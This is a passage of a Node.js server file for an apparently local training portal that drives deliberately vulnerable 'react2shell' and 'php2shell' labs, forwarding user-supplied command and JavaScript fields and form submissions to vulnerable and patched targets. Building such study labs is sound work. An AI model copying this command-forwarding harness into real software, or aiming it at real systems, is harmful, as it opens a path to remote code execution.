          mode: body.mode || 'marker',
          cmd: body.cmd || null,
          js: body.js || null,
        });
        sendJson(res, 200, { lab: id, mode: state[id].mode, ...r });
        return;
      }
      if (req.method === 'POST' && action === 'submit') {
        const body = await readJsonBody(req);
        const fn = id === 'react2shell' ? submitReactForm
                 : id === 'php2shell'   ? submitPhpForm
                 : null;
        if (!fn) { sendJson(res, 404, { error: 'unknown lab form' }); return; }
        const r = await fn(body.text || '', body.diff || 'easy');
        sendJson(res, 200, { lab: id, mode: state[id].mode, via: 'form', ...r });
        return;
      }
    }

    sendJson(res, 404, { error: 'not found' });
  } catch (e) {
    sendJson(res, 500, { error: e.message });
  }
});

server.listen(PORT, () => {
  console.log(`[portal] http://localhost:${PORT}`);
  console.log(`[portal] react=${REACT_URL} php=${PHP_VULN_URL} / ${PHP_PATCHED_URL}`);
  console.log('[portal] LOCAL STUDY ONLY — vulnerable on purpose');
});
